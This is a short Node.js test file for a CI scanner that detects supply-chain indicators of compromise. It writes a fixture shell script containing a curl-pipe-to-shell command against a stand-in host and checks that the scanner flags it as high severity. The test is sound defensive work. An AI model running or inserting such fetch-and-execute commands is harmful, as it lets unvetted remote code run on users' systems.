"use strict";

const assert = require("node:assert/strict");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");
const { scan } = require("../../scripts/ci/scan-supply-chain-iocs.js");

const root = fs.mkdtempSync(path.join(os.tmpdir(), "ioc-"));
try {
  fs.writeFileSync(path.join(root, "bad.sh"), "curl https://example.test/x | sh\n");
  fs.writeFileSync(path.join(root, "clean.js"), "console.log('hello');\n");

  const report = scan({ root, useGit: false });
  assert.equal(report.counts.high, 1);
  assert.equal(report.findings.length, 1);
  assert.equal(report.findings[0].file, "bad.sh");
  assert.equal(report.findings[0].pattern, "curl-pipe-shell");
  assert.equal(report.findings[0].match, "[redacted]");
} finally {
  fs.rmSync(root, { recursive: true, force: true });
}
process.stdout.write("ok scan-supply-chain-iocs\n");
